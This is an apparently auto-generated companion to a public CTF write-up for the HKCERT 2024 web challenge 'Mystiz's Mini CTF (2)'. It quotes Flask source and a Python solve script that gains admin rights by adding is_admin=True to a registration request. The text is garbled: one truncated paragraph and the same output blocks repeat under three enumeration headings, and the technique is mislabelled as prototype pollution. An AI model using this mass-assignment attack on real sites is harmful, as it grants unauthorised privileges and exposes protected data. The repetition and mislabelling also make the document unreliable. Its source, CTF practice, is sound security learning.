# Mystiz's Mini CTF (2)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D6EE52957E92EFBA`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** HKCERT CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 72 solves / 100 points Author: @Mystiz Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 72 solves / 100 points Author: @Mystiz Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Mystiz's Mini CTF (2) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

In the previous part's writeup, we discovered that this web application allows us to register and login to an account, view challenges and the scoreboard. Since we already had a high-level overview in this web application in the previous part, let's go straight into the source code! In this challenge, we can download a file: Note: This zip file is same as the one in part 1. In web/migrations/versions/96fa27cc07b9_init.py, we can see that FLAG_2 is inserted into table Challenge: As we can see, fl

```python
from flask import Blueprint, jsonify
from http import HTTPStatus, HTTPMethod
from flask_login import login_required, current_user

from app.db import db
from app.models.challenge import Challenge

route = Blueprint('admin_challenges', __name__)

@route.route('/', methods=[HTTPMethod.GET])
@login_required
def list_challenges():
    if not current_user.is_admin:
        return jsonify({'error': 'not an admin'}), HTTPStatus.FORBIDDEN

    challenges = Challenge.query.all()

    return jsonify({
        'challenges': [challenge.admin_marshal() for challenge in challenges]
    }), HTTPStatus.OK
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:02(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip       
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:03(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip       
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  inflating: web/requirements.txt    
  [...]
 extracting: web/app/__init__.py     
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_2 = os.env

### enumeration: Enumeration (command 2)

In the previous part's writeup, we discovered that this web application allows us to register and login to an account, view challenges and the scoreboard. Since we already had a high-level overview in this web application in the previous part, let's go straight into the source code! In this challenge, we can download a file: Note: This zip file is same as the one in part 1. In web/migrations/versions/96fa27cc07b9_init.py, we can see that FLAG_2 is inserted into table Challenge: As we can see, fl

```python
@route.route('/', methods=[HTTPMethod.GET])
@login_required
def list_challenges():
    if not current_user.is_admin:
        return jsonify({'error': 'not an admin'}), HTTPStatus.FORBIDDEN
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:02(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip       
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:03(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip       
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  inflating: web/requirements.txt    
  [...]
 extracting: web/app/__init__.py     
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_2 = os.env

### enumeration: Enumeration (command 3)

In the previous part's writeup, we discovered that this web application allows us to register and login to an account, view challenges and the scoreboard. Since we already had a high-level overview in this web application in the previous part, let's go straight into the source code! In this challenge, we can download a file: Note: This zip file is same as the one in part 1. In web/migrations/versions/96fa27cc07b9_init.py, we can see that FLAG_2 is inserted into table Challenge: As we can see, fl

```python
class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String, nullable=False)
    is_admin = db.Column(db.Boolean, default=False)
    password = <REDACTED_SECRET>, nullable=False)
    score = db.Column(db.Integer, default=0)
    last_solved_at = db.Column(db.DateTime)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:02(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip       
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.17|14:58:03(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip       
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  inflating: web/requirements.txt    
  [...]
 extracting: web/app/__init__.py     
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_2 = os.env

### exploitation: Exploitation

Armed with above information, we can get the flag of the challenge "A placeholder challenge" via the following steps: 1. Register a new account with additional POST parameter is_admin=True 2. Send a GET request to /api/admin/challenges/ To automate the above steps, I wrote the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
import requests
import random
import string
from bs4 import BeautifulSoup

class Solver():
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.REGISTER_ENDPOINT = f'{self.baseUrl}/register/'
        self.ADMIN_LIST_CHALLENGES_API_ENDPOINT = f'{self.baseUrl}/api/admin/challenges/'

    @staticmethod
    def getRandomString(length):
        return ''.join(random.choice(string.ascii_letters) for i in range(length))

    def register(self):
        self.username = Solver.getRandomString(10)
        self.password = <REDACTED_SECRET>

        data = {
            'username': self.username,
            'password': self.password,
            'is_admin': 'True'
        }
        responseStatusCode = self.session.post(self.REGISTER_ENDPOINT, data=data).status_code
        if responseStatusCode == 404:
            print('[-] Unable to register a new account')
            exit(0)        

        print(f'[+] Registered successfully. Username: {self.username} | Password: <REDACTED_SECRET>')

    def getFlag(self):
        challenges = self.session.get(self.ADMIN_LIST_CHALLENGES_API_ENDPOINT).json()['challenges']

        challengeDescription = str()
        for challenge in challenges:
            isFlag1Challenge = True if challenge['title'] == 'A placeholder challenge' else False
            if not isFlag1Challenge:
                continue

            challengeDescription = challenge["description"]
            break

        if not challengeDescription:
            print('[-] Unable to get the flag')
            exit(0)
        
        flag = BeautifulSoup(challengeDescription, 'html.parser').code.text
        print(f'[+] We got the flag! {flag}')

    def solve(self):
        self.register()
        self.getFlag()

def main():
    # baseUrl = 'http://localhost:5000' # for local testing
    baseUrl = 'https://c16a-minictf-1-t195-4qnjznemcwmox2j5r57z6qe4.hkcert24.pwnable.hk'
    solver = Solver(baseUrl)

    solver.solve()

if __name__ == '__main__':
    main()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(2))-[2024.11.14|19:48:19(HKT)]
└> python3 solve.py
[+] Registered successfully. Username: vujmHFcyvV | Password: <REDACTED_SECRET>
[+] We got the flag! <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
